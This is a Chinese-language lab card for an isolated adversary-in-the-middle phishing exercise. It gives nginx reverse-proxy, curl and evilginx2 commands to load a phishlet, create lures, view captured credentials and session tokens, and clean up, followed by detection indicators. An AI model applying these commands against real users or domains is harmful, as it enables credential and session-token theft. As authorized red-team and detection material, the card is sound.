# AiTM 演练环境与会话核对（R-IA-03，含 R-KALI-266 补写）

- 服务：TLS 反向代理演练环境、上游登录页与 evilginx2 本地配置 ｜ 端口：`<HTTPS_PORT>`、`<UPSTREAM_PORT>`、`<DNS_PORT>`（仅隔离测试） ｜ 动作：检查 nginx 反向代理配置、验证测试登录与会话重定向、核对代理捕获日志、加载自定义 phishlet 并创建 lure ｜ 工具：`nginx`、`curl`、`openssl`、`evilginx2` 3.3.0 Community Edition ｜ 适用系统与版本：WSL2 Kali GNU/Linux Rolling；nginx 1.30.4、curl 8.x、OpenSSL 3.x、evilginx2 3.3.0 本机 CLI 实测 ｜ 前提：仅在本地隔离环境或书面授权测试域进行；不向真实用户发送链接、不收集真实凭据、不把测试 phishlet 或 lure 部署到公网；测试结束停止代理、删除 lure/证书/日志与临时配置 ｜ 占位符：`<TEST_DOMAIN>`、`<TEST_HOST>`、`<TEST_USER>`、`<TEST_VALUE>`、`<LOOPBACK_IP>`、`<HTTPS_PORT>`、`<UPSTREAM_PORT>`、`<DNS_PORT>`、`<CERT_FILE>`、`<KEY_FILE>`、`<NGINX_CONF>`、`<LAB_DIR>`、`<COOKIE_JAR>`、`<CAPTURE_LOG>`、`<HEADER_FILE>`、`<PHISHLET_NAME>`、`<PHISHLET_DIR>`、`<EG_CONFIG_DIR>`、`<LURE_ID>`、`<SESSION_ID>` ｜ 证据状态：靶场实测（既有卡）/文档核对（R-KALI-266 补写）

## 本地 TLS 反向代理闭环

`nginx -t -c <NGINX_CONF> -p <LAB_DIR>`
条件：需要先检查隔离环境中的 nginx 配置语法与路径时使用；`<NGINX_CONF>` 只代理本地测试上游 `<UPSTREAM_PORT>`。
作用：本机输出 `syntax is ok` 与 `test is successful`；配置中应核对 TLS 证书、`proxy_pass`、Host 与 `X-Forwarded-Proto` 设置。
`nginx -c <NGINX_CONF> -p <LAB_DIR> && sleep 1 && curl -sS --cacert <CERT_FILE> --resolve <TEST_HOST>:<HTTPS_PORT>:<LOOPBACK_IP> -D <HEADER_FILE> -o /dev/null https://<TEST_HOST>:<HTTPS_PORT>/login`
条件：启动隔离 TLS 反向代理后，验证测试主机能够经代理访问上游登录页时使用；不要把该配置用于真实目标。
作用：本机返回 `200`，头部经代理返回 `Set-Cookie` 测试会话属性；上游监听 `<UPSTREAM_PORT>`，代理监听 `<HTTPS_PORT>`。
`curl -sS --cacert <CERT_FILE> --resolve <TEST_HOST>:<HTTPS_PORT>:<LOOPBACK_IP> -c <COOKIE_JAR> -b <COOKIE_JAR> -D - -o /dev/null --data 'user=<TEST_USER>&pass=<TEST_VALUE>' https://<TEST_HOST>:<HTTPS_PORT>/session`
条件：需要用不含真实凭据的测试表单验证代理后的提交与重定向时使用；`<TEST_USER>`、`<TEST_VALUE>` 为测试占位值。
作用：本机返回 `302` 与 `Location: /welcome`，并写入测试会话 Cookie；随后携带 Cookie 请求 `/welcome` 得到上游欢迎页，证明测试会话经代理转发。
`curl -sS --cacert <CERT_FILE> --resolve <TEST_HOST>:<HTTPS_PORT>:<LOOPBACK_IP> -b <COOKIE_JAR> https://<TEST_HOST>:<HTTPS_PORT>/welcome | grep -o '<span[^>]*>[^<]*</span>'`
条件：需要确认代理后的会话 Cookie 已被上游识别时使用；只检查本地测试欢迎页标记。
作用：本机返回欢迎页中的会话值 `ok`，说明代理保留了测试 Cookie；真实环境还应核对 Secure、HttpOnly、SameSite、HSTS 与会话固定防护。

## 代理日志与捕获字段

`grep -E 'host=|cookie=|set_cookie=|upstream=' <CAPTURE_LOG> | tail -n 10`
条件：需要验证反向代理是否记录了请求主机、测试 Cookie、响应 Set-Cookie 与上游地址时使用；日志可能包含敏感测试值，不应原样分享。
作用：本机日志显示 `host=<TEST_HOST>`、测试 Cookie、Set-Cookie 属性与 `upstream` 地址；真实代理应限制日志访问并脱敏认证材料。
`tail -n 20 <HEADER_FILE>`
条件：需要核对测试登录页响应头与状态行时使用；`<HEADER_FILE>` 为 `curl -D` 输出。
作用：本机头部包含 `200`、代理 `Server` 与带 `HttpOnly`/`SameSite=Lax` 的测试 Cookie；本机未配置 HSTS，生产环境需单独核对。

## Evilginx 自定义 phishlet 与 lure 核对（仅本地）

`printf 'config domain <TEST_DOMAIN>\nconfig ipv4 external <LOOPBACK_IP>\nconfig autocert off\nphishlets hostname <PHISHLET_NAME> <TEST_HOST>\nphishlets enable <PHISHLET_NAME>\nlures create <PHISHLET_NAME>\nlures\nexit\n' | timeout 8 evilginx2 -c <EG_CONFIG_DIR> -p <PHISHLET_DIR> -developer`
条件：仅在本地隔离目录、自定义测试 phishlet 与 `-developer` 模式下验证加载、hostname、启用和 lure 创建时使用；`<TEST_DOMAIN>` 需要与自定义 phishlet 的 `proxy_hosts` 匹配，`<PHISHLET_DIR>` 只包含测试配置。
作用：本机 evilginx2 3.3.0 输出 `server domain set`、`hostname set`、`enabled phishlet` 和 `created lure with ID`，并显示 lure URL；本机验证的是 CLI 配置与自定义 phishlet 流程，未验证真实 DNS/TLS 证书签发、回调域名或对外收集，不得把测试 lure 发到公网。
`printf 'lures <LURE_ID>\nexit\n' | timeout 5 evilginx2 -c <EG_CONFIG_DIR> -p <PHISHLET_DIR> -developer`
条件：需要在本地重新打开配置并核对已创建 lure 的字段时使用；`<LURE_ID>` 为上一命令输出的测试编号。
作用：本机可查看该 lure 的 phishlet、hostname、path 与暂停状态；真实演练应核对域名解析、TLS 证书、访问日志与销毁记录，测试结束后删除 lure 和临时配置。

本机验证了 nginx TLS 反向代理、表单提交到欢迎页的会话闭环、代理捕获日志字段，以及 evilginx2 3.3.0 自定义 phishlet 加载、hostname、enable 与 lure 创建。没有向真实用户发送链接、没有接入真实身份提供商、没有收集真实凭据；evilginx2 的真实端口监听、公网证书和上游改写规则需要在合规演练环境中另行核对。相关阅读：[ConsentFix.md](ConsentFix.md)、[OAuth同意钓鱼.md](OAuth同意钓鱼.md)、[网关绕过载体.md](网关绕过载体.md)。

### 会话核对、配置查看与停用清理（R-KALI-266 补写）

以下命令按 evilginx2 v3.3.0 `core/terminal.go` 的子命令定义核对，未在本机重新执行（文档核对）；仅对本地隔离配置目录 `<EG_CONFIG_DIR>`、测试 phishlet 目录 `<PHISHLET_DIR>` 与测试会话使用，不输出或上传真实凭据、令牌或测试 lure。

`printf 'config\nexit\n' | timeout 5 evilginx2 -c <EG_CONFIG_DIR> -p <PHISHLET_DIR> -developer`
条件：需要核对当前 evilginx2 配置变量（domain、ipv4、autocert 等）时使用；`config` 输出可能包含 gophish `api_key` 等敏感项，截图或转存前先脱敏。
作用：`config` 显示全部配置变量；`config domain`/`config autocert off` 等为既有可写子命令；`-developer` 用于本地测试模式。
`printf 'sessions\nexit\n' | timeout 5 evilginx2 -c <EG_CONFIG_DIR> -p <PHISHLET_DIR> -developer`
条件：需要查看本地演练捕获的测试会话列表（id、phishlet、username、password、tokens、remote ip、time 等列）时使用；仅限隔离测试库，输出含测试凭据/令牌，不得写入报告或仓库。
作用：`sessions` 列出已保存会话；`sessions <SESSION_ID>` 查看单条会话的 landing url、user-agent 与创建/更新时间；空库时提示 `no saved sessions found`。
`printf 'sessions <SESSION_ID>\nexit\n' | timeout 5 evilginx2 -c <EG_CONFIG_DIR> -p <PHISHLET_DIR> -developer`
条件：需要核对某条本地测试会话的落地页、User-Agent、来源地址与时间字段时使用；`<SESSION_ID>` 取自上一条 `sessions` 输出；不得对真实用户会话执行。
作用：`sessions <SESSION_ID>` 输出该会话的 id、phishlet、username、password、tokens、landing url、user-agent、remote ip、create time、update time 等字段；用于确认测试会话是否完成捕获，不能证明真实 AiTM 对真实身份提供商有效。
`printf 'phishlets disable <PHISHLET_NAME>\nexit\n' | timeout 5 evilginx2 -c <EG_CONFIG_DIR> -p <PHISHLET_DIR> -developer`
条件：本地演练结束或需要停用测试 phishlet 时使用；`<PHISHLET_NAME>` 为自定义测试 phishlet 名称。
作用：`phishlets disable <PHISHLET_NAME>` 禁用指定 phishlet；`phishlets`/`phishlets <PHISHLET_NAME>` 查看状态与详情；`phishlets enable` 的既有命令见上文。
`printf 'phishlets get-hosts <PHISHLET_NAME>\nexit\n' | timeout 5 evilginx2 -c <EG_CONFIG_DIR> -p <PHISHLET_DIR> -developer`
条件：本地测试需要生成 hosts 条目把测试域指向回环地址时使用；只打印条目，不自动修改系统 `/etc/hosts`，测试后手工移除。
作用：`phishlets get-hosts <PHISHLET_NAME>` 生成 hosts 文件条目用于 localhost 测试；evilginx2 3.3.0 中生成 lure 链接使用 `lures get-url <LURE_ID>`，没有 `phishlets get-urls` 子命令。
`printf 'sessions delete all\nexit\n' | timeout 5 evilginx2 -c <EG_CONFIG_DIR> -p <PHISHLET_DIR> -developer`
条件：仅在演练结束后清理本地测试会话库时使用；确认配置目录指向隔离实例，操作不可恢复地删除本地会话记录。
作用：`sessions delete all` 删除所有已记录会话；也可在 `sessions` 会话中按编号删除，但清理前先核对不影响需保留的演练审计记录。

## 预期输出与失败分支

- `nginx -t` 失败时先检查 `<NGINX_CONF>` 的证书/密钥路径、临时目录与端口；启动后无响应应检查监听地址与代理上游是否仍在运行。
- TLS 握手失败通常是测试证书 SAN 不含 `<TEST_HOST>`、`--cacert` 未指定或端口不匹配；测试证书仅用于隔离环境。
- 表单提交后没有 `302` 或欢迎页没有测试会话值，核对 `-c/-b` Cookie jar、代理 Host 头、上游 Cookie 域和重定向路径。
- evilginx2 报 `failed to load phishlet` 时检查 `proxy_hosts` 与 `login.domain` 是否匹配、是否指定 hostname；报绑定端口错误时检查权限与端口占用，不要直接改到生产端口或对外暴露。
- 任意命令出现真实凭据、真实用户或真实目标指标时应立即停止并移出报告；本地 mock 的成功不能作为真实 AiTM 有效性的结论。
- `sessions` 空库输出 `no saved sessions found`；`sessions <SESSION_ID>` 的测试输出含 username/password/tokens 等敏感字段，仅用于本地核对，不得复制到报告或公开渠道；`sessions delete all` 会删除本地会话库记录，执行前确认不影响需保留的审计证据。
- `config` 输出包含全部配置变量（包括 gophish `api_key`、domain、ipv4、autocert 等），共享前应脱敏；`phishlets get-hosts` 只生成 hosts 条目，不会自动写入系统 hosts 文件；`phishlets disable` 后需重新核对监听端口与证书状态。
- evilginx2 3.3.0 中没有 `sites` 与 `phishlets get-urls` 命令；对应能力由 `lures`/`lures get-url` 与 `phishlets get-hosts` 提供，不要照搬无效命令。

## 对应检测观测

- 身份提供商登录日志：异常代理域名、异常登录来源、MFA 提示/成功后立即出现的会话活动、同一用户短时间跨设备或跨 IP 复用。
- Web 代理与 DNS 日志：新出现的相似域名、非预期 TLS 证书、Host/SNI 不一致、登录页面重定向链与异常 POST 路径；保留时间线并关联证书透明日志。
- 终端与邮件日志：用户访问链接、输入凭据的页面来源、下载/重定向链路；不得把本地测试 lure 和测试日志当作真实告警。
- 演练收尾核对：停止代理与 evilginx、删除 lure 与测试配置、清理 Cookie/日志/证书并确认无外部监听；使用 `sessions delete all` 清理本地测试会话库，`config` 输出中的测试 `api_key` 等按凭据保护。

## 来源与许可

- 项目自行补写，MIT 许可；在 WSL2 Kali GNU/Linux Rolling 隔离环境使用 nginx 1.30.4、curl、OpenSSL 与 evilginx2 3.3.0 验证 TLS 反代、测试会话流程、代理日志和自定义 phishlet CLI（2026-12-23）。
- 参考：nginx 反向代理与 TLS 配置文档、evilginx2 3.3.0 命令行帮助、OAuth/OIDC 与会话 cookie 安全属性公开文档。
- 来源：evilginx2 v3.3.0 源码 `core/terminal.go`（kgretzky/evilginx2），<https://github.com/kgretzky/evilginx2>，提交 `55579600ca826a94b328d5e0cb35740045a35b2e`；取得 2026-12-26；许可 BSD-3-Clause（仅核对 `config`/`sessions`/`phishlets`/`lures` 子命令定义与字段，未复制代码）；R-KALI-266 补写命令为文档核对。
- 卡片不包含真实目标、真实凭据、真实用户或真实 phishlet；所有测试域名、路径和端口均使用占位符。
